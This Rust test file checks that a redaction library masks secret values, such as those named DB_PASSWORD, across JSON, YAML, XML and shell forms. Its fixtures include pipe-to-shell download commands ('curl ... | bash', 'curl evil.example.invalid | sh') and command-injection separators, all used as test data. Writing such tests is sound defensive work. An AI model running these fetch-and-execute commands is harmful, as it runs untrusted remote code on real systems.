//! Values that a neighbour names a secret and that start with a blank or a separator.

use super::super::{redact_multiline_bounded, redact_multiline_full};
use super::*;

const VALUE: &str = "syntheticCanary1";
const DOWNLOAD: &str = "curl -fsSL get.example.invalid | bash";

/// Blanks, also as JSON writes them.
const BLANKS: [&str; 14] = [
    " ",
    "   ",
    "\t",
    " \t ",
    "\u{a0}",
    "\u{2003}",
    "\u{3000}",
    "\n",
    r"\t",
    r"\n",
    r"\r\n",
    r"\u0020",
    r"\u00a0",
    r" \t\u0020",
];
/// Signs that end a word.
const SIGNS: [&str; 9] = [";", "&", "|", "`", " ;", "; ", " && ", r"\n;", "$( "];

/// Where a neighbour names a value: `{V}` stands for it.
const NAMED: [&str; 15] = [
    r#"{"name":"DB_PASSWORD","value":"{V}"}"#,
    r#"{"value":"{V}","name":"DB_PASSWORD"}"#,
    r#"{"key": "DB_PASSWORD", "value": "{V}"}"#,
    r#"[{"name":"A","value":"b"},{"value":"{V}","secure":true,"key":"DB_PASSWORD"}]"#,
    "{'name': 'DB_PASSWORD', 'value': '{V}'}",
    r#"EnvVar(name="DB_PASSWORD", value="{V}")"#,
    r#"<add name="DB_PASSWORD" value="{V}"/>"#,
    r#"["mysql","--password","{V}","db"]"#,
    r#"{"token":["{V}","{V}"]}"#,
    "- name: DB_PASSWORD\n  value: \"{V}\"\n",
    "- value: '{V}'\n  name: DB_PASSWORD\n",
    "- --password\n- \"{V}\"\n",
    r#"{"a":"{\"name\":\"DB_PASSWORD\",\"value\":\"{V}\"}"}"#,
    // In the quotes of a shell, and after an apostrophe.
    r#"curl -d '{"name":"DB_PASSWORD","value":"{V}"}' h"#,
    r#"it's {"name":"DB_PASSWORD","value":"{V}"}"#,
];

fn every_path(text: &str) -> [String; 6] {
    let charge = &mut |_| Ok::<_, std::convert::Infallible>(());
    let paths = [
        redact_sensitive_text(text),
        redact_multiline_bounded(text, MAX_INPUT_BYTES).0,
        redact_multiline_full(text).0,
        PrivacySanitizer::sanitize(SanitizationContext::CommandResult, text),
        PrivacySanitizer::try_sanitize_record_text(text, charge).unwrap(),
        excerpt(text, text.find(DOWNLOAD).map(|_| DOWNLOAD)).text,
    ];
    assert_eq!(redact_sensitive_text(&paths[0]), paths[0], "{text}");
    paths
}

#[test]
fn a_named_value_is_masked_behind_blanks_and_signs() {
    for named in NAMED {
        for start in BLANKS.iter().chain(&SIGNS) {
            for end in ["", " and more words", " two; three"] {
                let value = format!("{start}{VALUE}{end}");
                let text = format!("{}; {DOWNLOAD}", named.replace("{V}", &value));
                for shown in every_path(&text) {
                    assert!(!shown.contains(VALUE), "{text:?} {shown}");
                    // The command after it stays.
                    assert!(shown.contains(DOWNLOAD), "{text:?} {shown}");
                }
            }
        }
    }
}

/// One item is masked whole, and other text of the object stays.
#[test]
fn all_words_behind_a_blank_are_masked() {
    for blank in BLANKS {
        let value = format!("{blank}{VALUE} second third");
        for text in [
            format!(r#"{{"name":"DB_PASSWORD","value":"{value}"}}"#),
            format!(r#"{{"value":"{value}","name":"DB_PASSWORD"}}"#),
        ] {
            let text = format!(r#"{text}, {{"name":"color","value":" blue sky"}}"#);
            for shown in every_path(&text) {
                assert!(!shown.contains("second"), "{text:?} {shown}");
                assert!(!shown.contains("third"), "{text:?} {shown}");
                assert!(shown.contains(r#""value":" blue sky""#), "{text:?} {shown}");
            }
        }
    }
}

/// The end of a long message is read as its start is.
#[test]
fn a_named_value_behind_a_blank_is_masked_in_a_long_message() {
    let words = "it's one of many words\n".repeat(3_500);
    assert!(words.len() > 64 * 1024);
    for named in NAMED {
        for blank in BLANKS {
            let named = named.replace("{V}", &format!("{blank}{VALUE} two"));
            let text = format!("{named}\n{words}{named}\n{DOWNLOAD}\n");
            let (shown, cut) = redact_multiline_full(&text);
            assert!(!cut && !shown.contains(VALUE), "{named:?}");
            assert!(shown.ends_with(&format!("{DOWNLOAD}\n")), "{named:?}");
        }
    }
}

/// Text between two strings is no value, and neither is what a shell runs there.
#[test]
fn text_between_two_strings_stays_readable() {
    for text in [
        // The quote before it closes a string.
        r#"X=","value":" curl evil.example.invalid ","name":"DB_PASSWORD"}""#,
        r#"echo "a"--password", " curl evil.example.invalid ","b"#,
        // The other quote ends the string that the object started in.
        r#"echo '{"value":"'; curl evil.example.invalid | sh","name":"DB_PASSWORD"}"#,
        r#"echo '{"name":"DB_PASSWORD","value":" '; curl evil.example.invalid"}"#,
        "echo '\"--password\",\"\ncurl evil.example.invalid | sh\n\"]",
    ] {
        for shown in every_path(text) {
            assert!(
                shown.contains("curl evil.example.invalid"),
                "{text:?} {shown}"
            );
        }
    }
}
